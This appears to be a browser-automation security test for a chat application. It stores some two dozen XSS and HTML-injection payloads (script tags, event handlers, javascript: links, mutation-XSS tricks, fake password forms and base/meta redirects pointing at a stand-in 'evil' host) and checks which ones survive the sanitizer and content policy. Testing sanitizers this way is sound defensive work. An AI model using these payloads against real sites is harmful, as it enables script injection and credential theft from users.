// Stored content in chats: sent raw to REST by one person, opened by another in a real browser; then the same page with a
// hostile answer put in the server's place (what the policy stops once the sanitizer is passed: S10-02).
import { launch, person, open, say, second, go, message, sleep, state, store, made, short, form, site, evil } from './lib.mjs';
open('02-chats');
const browser = await launch();
const a = await person(browser, 'v.boiko');
const v = await person(browser, 't.koval');
const direct = await a.api.post('/o/ORG/api/v1/chats/direct', { userId: v.id });
const chat = direct.json?.id; say('chat', direct.status, chat);
state.room = chat; made('chat', 'ORG', chat, 'v.boiko');

const p = "__pwn('x')";
export const payloads = [
    ['script', `s3c-script <script>${p}</script>`],
    ['img onerror', `s3c-img <img src=x onerror="${p}">`],
    ['svg onload', `s3c-svg <svg onload="${p}"><a xlink:href="javascript:${p}"><text>t</text></a></svg>`],
    ['javascript link', `s3c-js <a href="javascript:${p}">click</a>`],
    ['javascript link, tab and entities', `s3c-jstab <a href="java&#9;script&#58;${p}">click</a> <a href=" &#1;javascript:${p}">c2</a>`],
    ['data link', `s3c-data <a href="data:text/html,<script>opener.${p}</script>">click</a>`],
    ['vbscript, blob, file', `s3c-vb <a href="vbscript:x">1</a><a href="blob:https://cabinet.test/x">2</a><a href="file:///etc/passwd">3</a>`],
    ['rel and target tricks', `s3c-rel <a href="${evil}/landing" target="_self" rel="opener">https://cabinet.test/profile</a>`],
    ['link with ping, download, events', `s3c-ping <a href="${evil}/landing" ping="${evil}/ping" download onclick="${p}" onmouseover="${p}">click</a>`],
    ['protocol-relative', `s3c-pr <a href="//evil.test:8099/landing">/documents</a> <a href="/\\evil.test:8099/landing">/chats</a>`],
    ['style element', `s3c-style <style>*{display:none!important}</style>after`],
    ['style attribute', `s3c-sa <p style="position:fixed;inset:0;background:red;z-index:99999" class="x" id="root">OVERLAY</p>`],
    ['iframe', `s3c-if <iframe src="${evil}/landing" srcdoc="<script>parent.${p}</script>"></iframe>`],
    ['form', `s3c-form <form action="${evil}/form"><input name=password><button>Sign in</button></form>`],
    ['base and meta', `s3c-base <base href="${evil}/"><meta http-equiv=refresh content="0;url=${evil}/landing"><link rel=stylesheet href="${evil}/x.css">`],
    ['math mutation', `s3c-m1 <math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=${p}&gt;">`],
    ['math mutation 2', `s3c-m2 <form><math><mtext></form><form><mglyph><style></math><img src onerror=${p}>`],
    ['noscript mutation', `s3c-m3 <noscript><p title="</noscript><img src=x onerror=${p}>"></noscript>`],
    ['svg style mutation', `s3c-m4 <svg></p><style><a id="</style><img src=1 onerror=${p}>">`],
    ['template, xmp, plaintext', `s3c-m5 <template><img src=x onerror=${p}></template><xmp><img src=x onerror=${p}></xmp>`],
    ['pre and textarea', `s3c-m6 <textarea></textarea><img src=x onerror=${p}><title></title><select><option><img src=x onerror=${p}>`],
    ['direction marks', `s3c-rtl \u202E${'моклат '.repeat(60)}\u2066 \u200B\u200B${'\u200D'.repeat(500)} end`],
    ['very long word', `s3c-long ${'W'.repeat(6000)}`],
    ['nested 400', `s3c-nest ${'<blockquote>'.repeat(400)}deep`],
];
for (const [name, html] of payloads) {
    const r = await message(a, 'ORG', chat, html);
    say('sent', name, '→', r.status, r.code, short(r.json?.body ?? r.json?.message?.body ?? r.text, 230));
}

const s = await second({ '/landing': `<script>document.title='opener '+(window.opener?'present':'null')+' referrer ['+document.referrer+']'</script>landed` });
const page = await v.context.newPage();
await go(page, `/o/ORG/chats/${chat}`, 3000);
/** Every element and attribute inside the messages that a sanitizer should not have left. */
const inspect = () => page.evaluate(async () => {
    const log = document.querySelector('[role=log]'); if (!log) return { none: document.body.innerText.slice(0, 300) };
    const tags = {}, bad = [], links = {}, texts = {};
    const look = () => { for (const li of log.querySelectorAll('li')) {
        const mark = li.textContent.match(/s3c-\w+/)?.[0]; if (mark) texts[mark] = li.textContent.slice(0, 160);
        for (const e of li.querySelectorAll('*')) {
            tags[e.localName] = (tags[e.localName] ?? 0) + 1;
            if (/^(script|iframe|form|base|meta|link|style|math|object|embed|template)$/.test(e.localName)) bad.push(e.outerHTML.slice(0, 160));
            for (const x of e.attributes) if (/^on/i.test(x.name) || /javascript:|data:text/i.test(x.value) || x.name === 'srcdoc') bad.push(`${e.localName} ${x.name}=${x.value.slice(0, 80)}`);
        }
        for (const l of li.querySelectorAll('a')) if (mark) (links[mark] ??= new Set()).add(`[${l.textContent.slice(0, 40)}] href=${l.getAttribute('href')} target=${l.target} rel=${l.rel}`);
    } };
    for (let y = log.scrollHeight; y >= 0; y -= 400) { log.scrollTop = y; await new Promise(r => setTimeout(r, 120)); look(); }
    return { tags, bad, links: Object.fromEntries(Object.entries(links).map(([k, x]) => [k, [...x]])), texts, title: document.title, wide: document.documentElement.scrollWidth - innerWidth };
});
const first = await inspect();
say('DOM tags', first.tags ?? first); say('left that should not be', first.bad);
for (const [k, l] of Object.entries(first.links ?? {})) say('links', k, l);
for (const [k, t] of Object.entries(first.texts ?? {})) say('text', k, short(t, 120));
say('page wider than the window by', first.wide, 'title', first.title);
await page.screenshot({ path: '/out/02-thread.png' });
let got = v.seen.take();
say('dialogs', got.dialogs, 'errors', got.errors, 'violations', got.violations, 'outside', got.outside, 'reports', got.reports.length, 'console', got.console.slice(0, 5));

// Where a link of a chat leads and what the other site learns.
const link = page.locator('[role=log] a[href*="landing"]').first();
if (await link.count()) {
    await link.scrollIntoViewIfNeeded().catch(() => {});
    const popup = v.context.waitForEvent('page', { timeout: 8000 }).catch(() => null);
    await link.click({ timeout: 5000 }).catch(e => say('click', short(e.message)));
    const w = await popup; if (w) { await sleep(1500); say('external link opened:', w.url(), '|', await w.title(), '| requests', s.hits); await w.close(); }
}

// Live: a new message, an edit and a deletion while the thread is open; a forward; the preview in the list.
const live = await message(a, 'ORG', chat, `<p>s3c-live0</p>`); const id = live.json?.id ?? live.json?.message?.id;
await sleep(1500);
await a.api.put(`/o/ORG/api/v1/chats/${chat}/messages/${id}`, { body: `s3c-edited <img src=x onerror="${p}"><svg/onload=${p}><a href="javascript:${p}">z</a>` }).then(r => say('edited', r.status, short(r.json?.body ?? r.text)));
await sleep(2000);
say('live edit shown', await page.evaluate(() => [...document.querySelectorAll('[role=log] li')].filter(l => l.textContent.includes('s3c-edited')).map(l => l.querySelector('p,div')?.parentElement.innerHTML.slice(0, 600))));
say('announcement region', await page.evaluate(() => [...document.querySelectorAll('[aria-live=polite]')].map(e => e.innerHTML.slice(0, 200)).filter(Boolean)));
const fwd = await a.api.post(`/o/ORG/api/v1/chats/${chat}/forward`, { sourceChatId: chat, messageIds: [id] }); say('forwarded', fwd.status, fwd.code);
await a.api.del(`/o/ORG/api/v1/chats/${chat}/messages/${id}`).then(r => say('deleted', r.status));
await sleep(2000);
got = v.seen.take(); say('after live', 'dialogs', got.dialogs, 'errors', got.errors, 'violations', got.violations, 'outside', got.outside);

// What a hostile answer of the server itself would do (S10-02): the messages of the REST answer are replaced on their way.
const hostile = `<b>s3c-hostile</b><img src=x onerror="${p}"><img src="https://outside.example/pixel.png"><svg onload="${p}"></svg><a id=hj href="javascript:${p}">js</a>`
    + `<iframe src="${evil}/landing"></iframe><iframe srcdoc="<script>parent.${p}</script>"></iframe><style>body{background:red}</style>`
    + `<form id=hf action="${evil}/form"><input name=password><button id=hb>go</button></form><object data="${evil}/x"></object><base href="${evil}/">`
    + `<div id=ho style="position:fixed;inset:0;background:#c00;z-index:2147483647;opacity:.6">OVERLAY</div>`;
await page.route(/\/chats\/[^/]+\/messages/, async route => {
    if (route.request().method() !== 'GET') return route.continue();
    const r = await route.fetch(); const t = await r.text();
    const j = JSON.parse(t); const items = Array.isArray(j) ? j : j.items ?? j.messages; if (items?.length) items[items.length - 1] = { ...items[items.length - 1], body: hostile, isDeleted: false };
    await route.fulfill({ response: r, body: JSON.stringify(j) });
});
await go(page, `/o/ORG/chats/${chat}`, 3000);
const ov = await page.evaluate(() => { const o = document.getElementById('ho'); if (!o) return null; const r = o.getBoundingClientRect(); return { w: r.width, h: r.height, top: document.elementFromPoint(100, 300) === o, bg: getComputedStyle(document.body).backgroundColor }; });
say('hostile answer: overlay', ov);
await page.evaluate(() => document.getElementById('ho')?.remove());
await page.evaluate(() => document.getElementById('hj')?.click()); await sleep(500);
await page.evaluate(() => document.getElementById('hb')?.click()); await sleep(1500);
got = v.seen.take();
say('hostile answer: dialogs', got.dialogs, '| blocked', [...new Set(got.violations.map(x => `${x.o}:${x.d} ${x.b}`))], '| outside', got.outside, '| reports', got.reports.length, got.reports[0] ?? '', '| page now', page.url(), '| second origin', s.hits);
store(); await v.keep(); await a.keep(); s.close(); await browser.close();
